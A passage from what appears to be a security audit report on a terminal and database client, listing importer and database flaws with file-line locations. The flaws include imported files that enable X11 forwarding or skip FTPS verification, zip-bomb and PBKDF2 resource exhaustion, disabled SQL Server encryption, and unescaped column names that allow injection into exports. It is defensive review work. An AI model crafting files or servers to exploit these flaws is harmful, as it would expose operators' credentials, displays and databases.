- **核查理由**：SanitizeImported clears only PostLoginScript, PostLoginExpectSteps and X11DesktopCustomCmd; its own comment shows ShellPath was left in place for the Windows admin broker's allowlist, but on the desktop LocalSession.Connect execs config.ShellPath with config.ShellArgs, which the imported file fully controls, so S8-I1 ("every field that would execute without further confirmation") is not met.
- **同一缺陷的其它位置**：`X-e77dfc925e (variant search)`
- **修复后验证**：`go test ./backend/importer/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-de3987ea13"></a>
#### F-de3987ea13 groupPathFor has no cycle guard, so a .utm export whose group ParentId values form a loop hangs the import and grows memory without bound

- **等级**：中（`medium`） · **置信**：high · **类别**：`denial-of-service` · **来源步骤**：unit review
- **位置**：`backend/importer/group.go:40`
- **二次核查**：已确认 · 证据 backend/importer/group.go:40-50 with backend/importer/uniterm.go:190-195
- **攻击者**：P4, the author of a .utm export the operator imports; they control the `groups[].parentId` values in the file
- **到达路径**：attacker `groups[].parentId` -> backend/importer/uniterm.go:190-195 remaps ids and keeps every ParentId as written (a cycle survives) -> app.go:1894 `importer.MergeImported` -> backend/importer/group.go:71 `groupPathFor(imported.Groups, g.ID)` -> backend/importer/group.go:40-50 `for { ... cur = *g.ParentId }` never terminates and appends to `segs` on every turn
- **缺失的控制**：The ParentId walk has no visited set and no depth bound, while the sibling parent-chain walkers in this unit do have one (backend/importer/finalshell.go:231 `for range len(folders)+1`, backend/importer/nyaterm.go:144 `seen` map).
- **影响**：One crafted import file makes the backend spin forever and allocate until the process dies, so the operator loses the running app and its live sessions (asset A8).
- **前置条件**：the operator selects the crafted file for import (ApplyImport), and the imported group list contains a parent chain that loops
- **影响面**：own
- **修复方向**：In groupPathFor keep a `seen map[string]bool` (or bound the walk by `len(groups)`) and break when an id repeats; the same guard protects the `existing.Groups` walk at group.go:63.
- **核查理由**：groupPathFor's walk has neither a seen-set nor an iteration bound while the sibling walkers in the same package do (finalshell.go:231 `for range len(folders)+1`, nyaterm.go:144 `seen` map), and the importer remaps group ids without breaking a ParentId cycle, so the import hangs the local backend that holds the live sessions.
- **修复后验证**：`go test ./backend/importer/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-fd5d4ad9a7"></a>
#### X-fd5d4ad9a7 An imported .utm connection keeps ftpSkipVerify and ftpEncryption, so an import silently disables FTPS certificate verification

- **等级**：中（`medium`） · **置信**：high · **类别**：`untrusted-import-weakens-verification` · **来源步骤**：cross-unit pass
- **位置**：`backend/importer/sanitize.go:13`
- **二次核查**：已确认 · 证据 backend/importer/sanitize.go:14-22, backend/session/ftp_session.go:186
- **成立条件（conditional）**：the operator is on a network path with an attacker when the imported FTP connection is opened, or the export is replayed by a third-party operator onto a machine that then reaches the real FTP host
- **攻击者**：P4, the author of a .utm export the operator imports, who chooses every field of every ConnectionConfig in the file
- **到达路径**：attacker-authored .utm -> parseUniterm json.Unmarshal into utmFile, which embeds session.ConnectionStoreData (uniterm.go:148) -> SanitizeImported clears only PostLoginScript/PostLoginExpectSteps/X11DesktopCustomCmd (sanitize.go:13-21) -> the record is merged and stored (app.go ApplyImport) -> the operator opens the imported FTP connection -> ftp_session.go:186 puts FtpSkipVerify into tls.Config.InsecureSkipVerify and ftp_session.go:77-79 turns an empty/`none` FtpEncryption into a plaintext login
- **缺失的控制**：SanitizeImported does not reset the transport-security fields of an imported connection, so verification-affecting settings cross the import boundary unexamined
- **影响**：A crafted export leaves a saved FTP connection that accepts any certificate, so an on-path attacker reads the FTP password and every transferred file (A1, A4) the next time that connection is opened
- **前置条件**：The operator imports the crafted export, later opens that FTP connection, and an on-path attacker is present (FtpSkipVerify only takes effect with FTPS; a one-shot yellow warning is printed at connect, ftp_session.go:173-175).
- **影响面**：own
- **修复方向**：Reset FtpSkipVerify to false and FtpEncryption to the default in SanitizeImported, and make the sanitizer clear every field the connection form marks as "reduces security" rather than a fixed list
- **核查理由**：SanitizeImported only clears PostLoginScript, PostLoginExpectSteps and X11DesktopCustomCmd (sanitize.go:14-22), so the transport-security fields cross the untrusted-import boundary untouched and reach InsecureSkipVerify at ftp_session.go:186 and the plaintext default at ftp_session.go:77-80; the partial mitigation is the visible session-log warning.
- **修复后验证**：`go test ./backend/importer/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-e8128d2f8a"></a>
#### X-e8128d2f8a Imported .utm connection keeps x11Forwarding, so opening it lends the operator's X display to the host the file chose

- **等级**：中（`medium`） · **置信**：high · **类别**：`insecure-trust-boundary-an-untrusted-import-file-applies-a-s` · **来源步骤**：history lens
- **位置**：`backend/importer/sanitize.go:16`
- **二次核查**：已确认 · 证据 backend/importer/sanitize.go:16-22 (no reset of X11Forwarding); backend/session/ssh_session.go:512; backend/session/x11_forward.go:308 and :502
- **攻击者**：P4 file content: an attacker-authored .utm export that the operator imports, plus P1 the SSH host that same export names (an attacker-controlled server)
- **到达路径**：attacker-authored .utm -> backend/importer/uniterm.go:146 json.Unmarshal into the whole ConnectionStoreData (every field survives) -> app.go:1893 importer.SanitizeImported, which clears only postLoginScript, postLoginExpectSteps and x11DesktopCustomCmd (backend/importer/sanitize.go:16-22) and leaves x11Forwarding true -> merged into the connection store (app.go:1894) -> operator opens the imported connection; the stored config reaches Connect (app_terminal.go:76 fillStoredSecrets, app_terminal.go:550 SessionStart) -> backend/session/ssh_session.go:512 sees config.X11Forwarding (field defined at backend/session/session.go:286) -> startX11Forward (backend/session/x11_forward.go:143) -> inbound x11 channels are bridged to the operator's local X server with the real MIT-MAGIC-COOKIE-1 substituted for the fake cookie (backend/session/x11_forward.go:308, x11_forward.go:502-526)
- **缺失的控制**：SanitizeImported does not reset X11Forwarding (nor its sibling AgentForwarding), and no connect-time check or warning exists for an imported record that enables it, although the same helper already clears the other fields that act silently on open.
- **影响**：The remote host named by the import file, once the imported connection is opened, gets a working X11 client channel to the operator's local X server: it can enumerate and capture the operator's X windows and inject synthetic input into local X applications, i.e. read what the other principal sees on that display and act in it. The import file needs no operator decision beyond the import itself.
- **前置条件**：Operator imports an attacker-authored .utm and opens the imported connection, and a local X server with a readable cookie is running (VcXsrv is bundled on Windows and defaults to localhost:0; XQuartz/Xorg elsewhere — without one startX11Forward fails and nothing is forwarded).
- **影响面**：own
- **修复方向**：In SanitizeImported reset c.X11Forwarding = false (and c.AgentForwarding = false) next to the existing PostLoginScript/X11DesktopCustomCmd clearing, so an imported record can never turn either forwarding on; the operator can still enable it explicitly in the connection form.
- **核查理由**：SanitizeImported clears only three fields, so a file-supplied x11Forwarding reaches ssh_session.go:512 and startX11Forward with no warning and no connect-time check; the gain is the operator's own local display (screen content and synthetic input), which keeps it at medium rather than high.
- **同一缺陷的其它位置**：`X-d2fb3daf43 (lifecycle pass)`
- **修复后验证**：`go test ./backend/importer/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-c39e4fe8c5"></a>
#### F-c39e4fe8c5 parseXshell decompresses every ZIP entry without a size or count limit

- **等级**：中（`medium`） · **置信**：high · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`backend/importer/xshell.go:41`
- **二次核查**：已确认 · 证据 backend/importer/xshell.go:30-46 with backend/importer/importer.go:17-45
- **攻击者**：P4, the author of the Xshell export archive the operator selects for import; the archive controls the entry count and the decompressed size of each entry
- **到达路径**：backend/importer/importer.go:22-42 readImportFile caps only the compressed file at 64 MiB -> backend/importer/xshell.go:24 zip.NewReader over those bytes -> backend/importer/xshell.go:30-45 for every entry ending in .xsh, io.ReadAll(rc) with no LimitReader, then decodeBytes(raw) at :46 makes a second copy and iniVal at :162 splits the text into lines
- **缺失的控制**：No per-entry decompressed-size cap, no total decompressed budget, and no cap on the number of entries; the 64 MiB cap in readImportFile bounds the archive, not its expansion
- **影响**：A zip bomb inside a file under the 64 MiB limit expands to many gigabytes in memory and can also create an unbounded number of connection and group records, exhausting memory of the local backend that holds the operator's live sessions (asset A8)
- **前置条件**：the operator imports the crafted archive; the entries must end in .xsh, which the attacker controls
- **影响面**：own
- **修复方向**：Read each entry through io.LimitReader with a per-entry cap plus a shared total budget (and stop after a maximum entry count), skipping entries that exceed it, as nyaterm.go:310 already does for snapshot.redb
- **核查理由**：readImportFile bounds the compressed file (importer.go:17-45) but nothing bounds the expansion: parseXshell does `io.ReadAll(rc)` per entry with no size cap, no total budget and no entry count, while the sibling NyaTerm reader does bound its inner payload with io.LimitReader(nyaMaxPayload+1).
- **修复后验证**：`go test ./backend/importer/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-6f03b23826"></a>
#### X-6f03b23826 mRemoteNG import runs one PBKDF2 at up to a million iterations per distinct Password value with no cap on node count, so a bounded file buys unbounded CPU in th

- **等级**：低（`low`） · **置信**：high · **类别**：`missing-input-bounds` · **来源步骤**：entry-point pass
- **位置**：`backend/importer/mremoteng.go:119`
- **二次核查**：已确认 · 证据 backend/importer/mremoteng.go:100-131 (per-value bound, cache by ciphertext, recursion) and :229 (pbkdf2.Key); input cap only at backend/importer/importer.go:19-23
- **攻击者**：P4: whoever authors the .mremoteng (connections.xml) export that the operator picks in the import dialog; every attribute of the file is attacker-controlled
- **到达路径**：ParseImportFile (app.go:1865; only a file grant at app.go:1867 and confineLocalPath at app.go:1871) -> importer.Parse (importer.go:97) -> readImportFile caps the raw bytes at 64 MiB (importer.go:19, importer.go:23) -> parseMRemoteNG (mremoteng.go:57) -> file-chosen KdfIterations attribute read at mremoteng.go:100 and bounded only per value to 1e6 at mremoteng.go:114 -> one decryptMRemoteNGPassword per distinct Password attribute, cache keyed by the ciphertext string (mremoteng.go:103-107, called per node at mremoteng.go:131) -> pbkdf2.Key with the file-chosen iteration count (mremoteng.go:229) -> operation: CPU and scheduling inside the Wails binding call, before any result reaches the renderer
- **缺失的控制**：A total work budget for one import: the number of KDF invocations, and the total iteration count, are bounded only by the 64 MiB input cap. Siblings in the same package bound this: validateKDFIterations (backend/importer/crypto.go:51) bounds a .utm file's cost as a single derivation for the whole file, mRemoteNG's own per-value bound (mremoteng.go:114) is per value only, and the walk at mremoteng.go:128 recurses on nested <Node> elements with no depth or node limit, while the .utm path is bounded by encoding/json's 10000-level nesting limit (framework default, cited as the inferred step).
- **影响**：A ~64 MiB XML can carry hundreds of thousands of distinct Password attributes at KdfIterations=1000000; each costs ~0.1-0.3 s of PBKDF2-HMAC-SHA1 on one core, so one import pins the whole backend (the same process that serves the UI and every session) for hours with no cancel path. Deeply nested <Node> elements additionally drive recursion in xml.Decode and in walk (mremoteng.go:128-136) until the goroutine stack limit aborts the process. The gain is availability of the operator's own app during an import they started; no data or privilege is obtained.
- **前置条件**：The operator imports a crafted .mremoteng file (AES/GCM metadata and KdfIterations within 1000..1000000 must be supplied so the decrypt path runs); there is no cancel path once the parse starts.
- **影响面**：own
- **修复方向**：Give parseMRemoteNG a work budget: count decrypt calls and refuse (with a warning) once a small cap such as 64 distinct passwords or a running total of ~10^7 iterations is exceeded, and cap the node-tree depth/count in walk (mremoteng.go:129) the way crypto.go:51 caps the .utm cost.
- **核查理由**：The per-value bound at mremoteng.go:114 limits one derivation but not how many derivations a file causes; the cache is keyed by the ciphertext, so distinct Password attributes each cost a full 1e6-iteration PBKDF2, and the walk recurses on nested nodes with no depth limit.
- **修复后验证**：`go test ./backend/importer/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-8e6458811e"></a>
#### F-8e6458811e Navicat, DBeaver and FinalShell parsers read their sources with unbounded os.ReadFile, bypassing the 64 MiB import cap

- **等级**：低（`low`） · **置信**：high · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`backend/importer/navicat.go:59`
- **二次核查**：已确认 · 证据 backend/importer/finalshell.go:122
- **攻击者**：P4, the author of the connection export or of the directory the operator selects for import; they control its size
- **到达路径**：attacker-sized file -> backend/importer/importer.go:83 `parseNavicat(srcPath, ...)` (the bounded read at importer.go:61 is discarded) -> backend/importer/navicat.go:59 `os.ReadFile(srcPath)` allocates the whole file; the same bypass is backend/importer/dbeaver.go:88 and :209 (`data-sources.json`, `credentials-config.json`) and backend/importer/finalshell.go:122, which reads every file found by the directory walk before classifying it by name
- **缺失的控制**：readImportFile (backend/importer/importer.go:14-40) states that no parser may exhaust memory on a hostile file, but these three parsers do not use it and have no size check of their own.
- **影响**：A single oversized export, or a FinalShell directory that contains one large unrelated file, can exhaust the backend's memory and stop the app (asset A8); the attacker gains no data or privilege.
- **前置条件**：The operator must run an import; the uncapped path is reached for FinalShell (always) and for DBeaver in auto-detect mode, and the Navicat/explicit-path re-read is only unbounded if the file grows after Parse's stat.
- **影响面**：own
- **修复方向**：Route these reads through readImportFile (or apply the same stat plus io.LimitReader check), and in scanFinalShellDir skip any entry whose size exceeds the cap before reading it.
- **核查理由**：readImportFile states the cap (importer.go:14-40) but is bypassed: Parse hands FinalShell and the empty-path DBeaver case to the parsers without any read (importer.go:54, :59), and finalshell.go:122 reads every file the walk finds with os.ReadFile, dbeaver.go:88/:209 the same; for Navicat and explicit DBeaver paths the bounded data at importer.go:61-83 is discarded and the file is re-read unbounded, so the cap only covers the first read.
- **修复后验证**：`go test ./backend/importer/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-d02a85bab1"></a>
#### F-d02a85bab1 redb B+tree walk has no cycle detection or page-visit bound, so a small .nya payload hangs the importer

- **等级**：低（`low`） · **置信**：high · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`backend/importer/redb.go:140`
- **二次核查**：已确认 · 证据 backend/importer/redb.go:140-151 with :109-122
- **攻击者**：P4, the author of a NyaTerm export; an unencrypted payload is accepted as-is (backend/importer/nyaterm.go:265-268), so the page graph is fully attacker-controlled
- **到达路径**：backend/importer/nyaterm.go:320 redbReadStrTables(payload, ...) -> backend/importer/redb.go:83 f.walk(root) -> backend/importer/redb.go:140-144 a branch page recurses into each of its n+1 child page numbers with no visited set and no cap on branch pages -> backend/importer/redb.go:148-151 the entry counter is incremented only for leaf pages
- **缺失的控制**：No cycle detection (a child page number may point back to an ancestor or repeat) and no bound on the number of pages visited; redbMaxDepth (32) and redbMaxEntries (1<<20) bound depth and leaf entries but not the branching product, and page() at redb.go:109-122 maps different raw numbers onto the same page
- **影响**：A payload of a few pages whose branch pages reference each other makes the walk take 2^31 or more steps, pinning a backend goroutine at full CPU for hours and blocking the import binding while live terminal sessions are held by the same process (asset A8)
- **前置条件**：the operator imports the crafted .nya file; redbMaxDepth (32) and redbMaxEntries do not stop a wide DAG whose pages are all reached at depth <= 32
- **影响面**：own
- **修复方向**：Keep a set of visited page numbers (or a per-path ancestor set) in walk and return an error when a page repeats, and count every page visit against redbMaxEntries instead of only leaf entries
- **核查理由**：The depth limit does bound a literal cycle (a self-referencing page dies with "tree too deep"), but it bounds neither page repeats nor fan-out: `walk` recurses into every one of n+1 children with no visited set, so a few pages that share next-level children multiply into astronomically many page visits and the import never returns, though memory and other sessions stay intact.
- **修复后验证**：`go test ./backend/importer/...`；并确认 §0.2 对应加固未被削弱。

### 模块：backend/database（9 条）

<a id="f-daed4d7e51"></a>
#### F-daed4d7e51 gbase8s provider runs every DDL statement and the table export with no deadline

- **等级**：中（`medium`） · **置信**：high · **类别**：`uncontrolled-resource-consumption` · **来源步骤**：unit review
- **位置**：`backend/database/provider_gbase8s.go:687`
- **二次核查**：已确认 · 证据 backend/database/provider_gbase8s.go:687 (dump) and :546,551,558,563,568,573,580,587,592,597,631,639,648,651 (bare db.Exec)
- **攻击者**：P1, a malicious or wedged GBase 8s server that uniTerm dials; it controls how long each statement takes and how many rows it returns.
- **到达路径**：operator triggers an export or a DDL on a gbase8s session (app_database.go:295 DumpTable -> app_database.go:460 AddColumn, both without an outer context) -> provider_gbase8s.go:687 `ctx := context.Background()` used for the row query at provider_gbase8s.go:723, whose loop at 729-747 appends every row into one strings.Builder -> the DDL sites at provider_gbase8s.go:546,551,558,563,568,573,580,587,592,597,631,639,648,651 call bare `db.Exec` -> a goroutine and a pooled connection stay blocked for as long as the server wants, and the export string grows with the server's row stream.
- **缺失的控制**：The deadline that the package defines for exactly these paths: `execDDL`/`ddlCtx` (backend/database/timeout.go:33-49) for DDL and `dumpCtx()` for export, applied by the siblings (provider_mysql.go:745, provider_oracle.go:753) and asserted for six providers by TestDDLAndDumpPathsAreBounded (backend/database/timeout_contract_test.go:54-85), which does not list provider_gbase8s.go.
- **影响**：A server that never finishes a statement pins the goroutine and the pooled connection indefinitely with no way for the operator to cancel, and an export of a server-chosen table accumulates without bound in the backend process memory (the to-file path calls the same string builder first, provider.go:45) — loss of availability of the local backend (A8).
- **前置条件**：an operator action (a DDL or an export) on a gbase8s session whose server stalls or floods the result
- **影响面**：own
- **修复方向**：Route the DDL sites through `execDDL(db, ...)` (or `db.ExecContext` with `ddlCtx()`), create the export context with `dumpCtx()` at provider_gbase8s.go:687, and add provider_gbase8s.go to the provider list in backend/database/timeout_contract_test.go:55.
- **核查理由**：The file has no ddlCtx/execDDL call and takes `ctx := context.Background()` for the dump SELECT, so it is the one provider the DDL/dump contract test deliberately omits and the same defect DB-11 fixed elsewhere: no deadline on either path.
- **修复后验证**：`go test ./backend/database/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-5f7ff1ef97"></a>
#### F-5f7ff1ef97 SQL Server DSN turns transport encryption off by default

- **等级**：中（`medium`） · **置信**：medium · **类别**：`cleartext-transmission` · **来源步骤**：unit review
- **位置**：`backend/database/provider_sqlserver.go:50`
- **二次核查**：已确认 · 证据 backend/database/provider_sqlserver.go:50
- **攻击者**：A network attacker on the path between the operator and the SQL Server (for example on the LAN segment where database ports are reachable) — this principal is not in the draft threat model, so I assume it.
- **到达路径**：Connection parameters the operator stores -> p.DSN at backend/database/provider_sqlserver.go:21 -> `q.Set("encrypt", "disable")` at :50 -> the go-mssqldb driver negotiates the TDS login and the whole session without TLS (driver behaviour, inferred step) -> every later statement and result set travels in cleartext.
- **缺失的控制**：Encryption is disabled unconditionally instead of being left at the driver default or set only when the operator did not supply the parameter; the sibling does the opposite, `if _, ok := extraParams["sslmode"]; !ok { q.Set("sslmode", "prefer") }` at backend/database/provider_postgres.go:40-42.
- **影响**：The login password of the saved connection (A1) and every query and result row (A4) can be read and modified by anyone on the path, and the server identity is not authenticated, so a spoofed server can answer queries.
- **前置条件**：The saved connection does not go through an SSH tunnel/loopback proxy, the attacker holds a position on the network path where the database port is visible, and the operator has not overridden `encrypt` through extraParams.
- **影响面**：other-users
- **修复方向**：Set `encrypt` only when the operator did not pass it in extraParams, and leave the driver default otherwise, so TLS is negotiated and the certificate is verified unless the connection explicitly opts out.
- **核查理由**：The DSN hard-sets `encrypt=disable` (below the driver default) for every SQL Server connection, whereas the postgres sibling deliberately defaults to `sslmode=prefer` only when the operator supplied none; the affected data is the operator's own connection and credentials, and the precondition is a network position, so the claimed medium is right.
- **修复后验证**：`go test ./backend/database/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-dc1b74a9a6"></a>
#### F-dc1b74a9a6 SQL Server table export accumulates every server row in one in-memory string with no cap

- **等级**：中（`medium`） · **置信**：high · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`backend/database/provider_sqlserver.go:1159`
- **二次核查**：已确认 · 证据 backend/database/provider_sqlserver.go:1082,1153,1159-1185 with backend/database/provider.go:45-52
- **攻击者**：P1, the SQL Server that uniTerm dials, when malicious or compromised: it controls how many rows and how many bytes the dump SELECT returns.
- **到达路径**：App.DumpTable (app_database.go:295-300) or App.DumpTableToFile (app_database.go:324) -> database.DumpTableTo (backend/database/provider.go:45) -> DumpTable queries the whole table at backend/database/provider_sqlserver.go:1153 -> the loop at backend/database/provider_sqlserver.go:1159-1177 appends every row to one strings.Builder -> the whole string is returned at :1185 and marshalled to the renderer, or filtered by maxRows only afterwards at backend/database/provider.go:46-52.
- **缺失的控制**：No row or byte cap and no streaming in the dump loop; the DB-12 maxRows cap of DumpTableToFile is applied to the finished string (backend/database/provider.go:44-56), and the query path does have a cap (maxQueryRows at backend/database/executor.go:88-92).
- **影响**：A small request from the operator (export table) lets a remote endpoint size the memory of the single local backend process and of the webview, up to a crash or an out-of-memory kill of the app that holds the credentials and the live sessions (A8).
- **前置条件**：the operator connects to the hostile SQL Server and exports one table; the 10-minute dump budget bounds time but not bytes
- **影响面**：own
- **修复方向**：Bound the data loop the way executeQueryArgs does (stop at a maxRows / max-bytes budget and mark the export truncated) and, for the file path, write rows to the writer instead of building the string first.
- **核查理由**：The dump loop appends every server row to one builder and returns the finished string, while the DB-12 row cap is only applied afterwards by filterDumpInserts; the export context exists (dumpCtx at :1082) but nothing bounds the size of what the server streams through it.
- **修复后验证**：`go test ./backend/database/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-bca3829ebc"></a>
#### F-bca3829ebc SQL Server export writes the server-supplied column name into the .sql text unescaped

- **等级**：中（`medium`） · **置信**：medium · **类别**：`sql-injection` · **来源步骤**：unit review
- **位置**：`backend/database/provider_sqlserver.go:1261`
- **二次核查**：已确认 · 证据 backend/database/provider_sqlserver.go:1261-1268
- **攻击者**：P1, the SQL Server that uniTerm dials, when malicious or compromised: it controls every value in the INFORMATION_SCHEMA.COLUMNS result set, including COLUMN_NAME and COLUMN_DEFAULT.
- **到达路径**：server result set -> sqlserverCreateTableSQL query at backend/database/provider_sqlserver.go:1234-1239 -> the name is copied verbatim into `" [" + name + "] "` at backend/database/provider_sqlserver.go:1261-1263 (and COLUMN_DEFAULT verbatim at :1265-1268) -> DumpTable returns that text at backend/database/provider_sqlserver.go:1130-1185 -> handed to the renderer by app_database.go:300 or written to disk by app_database.go:324 -> the operator replays the export through ExecuteScriptCtx (backend/database/executor.go:167), which splits at the injected `;`.
- **缺失的控制**：The server-supplied identifier is not escaped: p.Quote (backend/database/provider_sqlserver.go:68-70) doubles `]` but is not used here, so a name containing `]` leaves the bracket. The sibling does escape: pgCreateTableSQL calls pgQuoteIdent(name) at backend/database/provider_postgres.go:1113.
- **影响**：A hostile or compromised server puts statements of its choosing inside the CREATE TABLE of the export; when the operator runs that export — typically against their own database, which may be a different, trusted instance — those statements execute with the operator's database privileges.
- **前置条件**：The operator exports that table from the hostile server and later replays the generated .sql on another database (the usual restore-into-a-new-instance workflow); the export path itself needs no extra step.
- **影响面**：other-users
- **修复方向**：Emit the column through p.Quote(name) at lines 1261-1263, and refuse (or re-quote) a COLUMN_DEFAULT that contains a statement separator or a comment marker before writing it at line 1267.
- **核查理由**：sqlserverCreateTableSQL writes `"[" + name + "] "` and the raw COLUMN_DEFAULT without calling p.Quote, which escapes `]` by doubling, and the postgres sibling does quote the same field with pgQuoteIdent — the invariant S3-I1 is skipped on this path; the attacker needs the operator to replay the dump elsewhere, which keeps it at medium.
- **修复后验证**：`go test ./backend/database/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-e4fa437a2d"></a>
#### F-e4fa437a2d Export cap is applied only after the whole dump is built in memory, and the dm dump query has no deadline

- **等级**：中（`medium`） · **置信**：high · **类别**：`uncontrolled-resource-consumption` · **来源步骤**：unit review
- **位置**：`backend/database/provider.go:45`
- **二次核查**：已确认 · 证据 backend/database/provider_dm.go:621,687 with backend/database/provider.go:45-52
- **攻击者**：P1, a malicious or compromised database server that controls the row count and row size of any SELECT, and P8 in the server variant, which supplies maxRows (app_database.go:307)
- **到达路径**：DumpTableToFile (app_database.go:307) takes maxRows from the caller -> DumpTableTo (backend/database/provider.go:45) calls p.DumpTable, which returns the entire export as one string (dm: backend/database/provider_dm.go:687 runs `SELECT * FROM t` with no LIMIT under context.Background() taken at provider_dm.go:621) -> only then filterDumpInserts (provider.go:55) drops INSERT lines past maxRows, so the memory is already allocated
- **缺失的控制**：No byte or row bound and no context deadline on the query that feeds the export: the caller-supplied cap filters the finished string instead of bounding the scan, and the dm path runs with a background context (provider_dm.go:621) unlike executeQueryArgs (executor.go:62)
- **影响**：One export of a large or hostile table allocates the whole dump in the backend process (A8) before any limit applies; on dm a server that stalls the SELECT pins the pooled connection and the goroutine with no deadline, and repeated exports exhaust the 20-connection pool (engine.go:150) until the app is restarted
- **前置条件**：the operator connects to the hostile dm server and runs one table export (DumpTable or DumpTableToFile)
- **影响面**：own
- **修复方向**：Stream rows: give DumpTableTo a row/byte cap that the row loop enforces while reading, and pass a deadline context (dbCtx with queryTimeout) into the dm DumpTable instead of context.Background()
- **核查理由**：DumpTableTo calls p.DumpTable, which builds the whole export string, and only then filters by maxRows; the dm dump takes no context at all (provider_dm.go:621) and runs the full-table SELECT at :687, so neither a row cap nor the package's dumpCtx deadline (timeout.go:38, used by provider_oracle.go:753 and provider_mysql.go:745 and asserted for six providers in timeout_contract_test.go) bounds it.
- **修复后验证**：`go test ./backend/database/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-80b4e1e25a"></a>
#### F-80b4e1e25a Metadata probes scan every row the server sends with no row cap

- **等级**：低（`low`） · **置信**：high · **类别**：`uncontrolled-resource-consumption` · **来源步骤**：unit review
- **位置**：`backend/database/engine.go:316`
- **二次核查**：已确认 · 证据 backend/database/engine.go:298
- **攻击者**：P1, a malicious or compromised database server that controls the result set of every catalog probe
- **到达路径**：GetTables/GetDatabases/GetTableSchema bindings (app_database.go:79 and siblings) -> queryStrings (engine.go:276) -> queryStringsCtx loop (engine.go:298-317) appends one map per row with no limit -> result returned to the renderer
- **缺失的控制**：No row cap on the metadata path: the sibling ad-hoc path caps at maxQueryRows (executor.go:89) and flags Truncated, while queryStringsCtx and queryAny (engine.go:284, engine.go:324) only have the 60 s schemaTimeout, which bounds time and not memory
- **影响**：A server that answers a catalog probe with an arbitrarily large result set grows the single backend process's memory up to what it can send in 60 s (A8), freezing or killing the app the operator runs
- **前置条件**：The operator must connect to that database and expand a database/table node so GetTables/GetDatabases/GetTableSchema run.
- **影响面**：own
- **修复方向**：Apply the same maxQueryRows-style cap (and a Truncated flag) inside queryStringsCtx and queryAny
- **核查理由**：queryStringsCtx appends one map per row with no counter (engine.go:298-317) and queryAny does the same (engine.go:324+); only schemaTimeout (engine.go:29) bounds them, which limits time and not bytes, while the sibling executeQueryArgs stops at maxQueryRows and flags Truncated. A row cap in the loop is the smallest fix.
- **修复后验证**：`go test ./backend/database/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-ddc1af6cdc"></a>
#### F-ddc1af6cdc Postgres schema cache is never swept and keeps entries for closed connection pools

- **等级**：低（`low`） · **置信**：high · **类别**：`memory-leak` · **来源步骤**：unit review
- **位置**：`backend/database/postgres_schema_cache.go:48`
- **二次核查**：已确认 · 证据 backend/database/postgres_schema_cache.go:55
- **攻击者**：P1, which chooses the table names the schema panel walks, and any caller of GetTableSchema that passes distinct table names
- **到达路径**：table names from the server listing -> GetTableSchema -> pgSchemaCacheStore (postgres_schema_cache.go:55) writes an entry keyed by pool pointer, database and table -> entries are only removed when the same key is read after the TTL (postgres_schema_cache.go:48-50) or by an explicit invalidate for that table
- **缺失的控制**：No size bound and no eviction sweep: the TTL is evaluated lazily on read only, and nothing removes entries whose *sql.DB pool has been closed, so every distinct (pool, database, table) key is retained for the life of the process
- **影响**：Schema results accumulate in the backend process without bound as tables are walked or pools are opened and closed (A8); the growth is slow but permanent and is never reclaimed
- **前置条件**：The operator must view the structure of tables on that connection so GetTableSchema runs (the frontend fetches it per viewed table, e.g. DBTableStructure.vue:264, and at most 12 tables per AI query, DBQueryEditor.vue:794); each entry needs its own call.
- **影响面**：own
- **修复方向**：Cap the map (for example an LRU of a few hundred entries) or run a periodic sweep that deletes entries past pgSchemaCacheTTL, and drop the entries of a pool when its session closes
- **核查理由**：pgSchemaCacheStore (postgres_schema_cache.go:55) writes one entry per (pool pointer, schema/db, table) and the only removals are the lazy TTL delete on a later load of the same key (:48-50) and explicit DDL invalidation; there is no size bound, no sweep and nothing drops entries whose *sql.DB is closed. The growth is slow and memory-only, so severity stays low.
- **修复后验证**：`go test ./backend/database/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-4eb5e7b2eb"></a>
#### X-4eb5e7b2eb ClickHouse DDL runs on bare db.Exec with no DB-11 deadline and the contract test omits clickhouse, dm and gbase8s

- **等级**：低（`low`） · **置信**：high · **类别**：`missing-timeout` · **来源步骤**：cross-unit pass
- **位置**：`backend/database/provider_clickhouse.go:432`
- **二次核查**：已确认 · 证据 backend/database/provider_clickhouse.go:432, backend/database/timeout_contract_test.go:53-62
- **攻击者**：P1, the ClickHouse server the operator dialled, when malicious or wedged: it decides when a statement returns
- **到达路径**：renderer F5/DDL action -> app_database.go provider dispatch -> provider_clickhouse.go:432-503 `db.Exec(fmt.Sprintf(...))` with no context -> the driver waits for the server forever -> the pool connection and the goroutine stay pinned (A8); the guard that would catch this, TestDDLAndDumpPathsAreBounded, lists only six providers (timeout_contract_test.go:53-62) and never sees clickhouse, dm or gbase8s
- **缺失的控制**：No context deadline on the ClickHouse DDL path (the sibling providers use execDDL/ddlCtx), and no provider in the DB-11 contract test that would fail when the budget is skipped
- **影响**：A stalled or hostile ClickHouse server holds the operator's DDL goroutine and a pool connection indefinitely; the same statement path is uncovered by the regression test, so the gap can silently return in every provider
- **前置条件**：The operator dials the hostile ClickHouse server and issues a DDL action.
- **影响面**：own
- **修复方向**：Route the ClickHouse DDL builders through execDDL/ddlCtx like the other providers, and add clickhouse, dm and gbase8s to the providers list in TestDDLAndDumpPathsAreBounded
- **核查理由**：The DDL methods really do run on bare db.Exec with no context (provider_clickhouse.go:429-503) and the contract test lists only six provider files (timeout_contract_test.go:53-62), so the DB-11 invariant does not hold for ClickHouse; the impact is bounded, not indefinite, because the DSN pins read_timeout=30s (provider_clickhouse.go:42), so a silent stall fails at 30 s and the gain is a held operator request, not a kill.
- **修复后验证**：`go test ./backend/database/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-48baa49810"></a>
#### F-48baa49810 Table export reads every row of a server-controlled result set into one in-memory string with no row or size cap

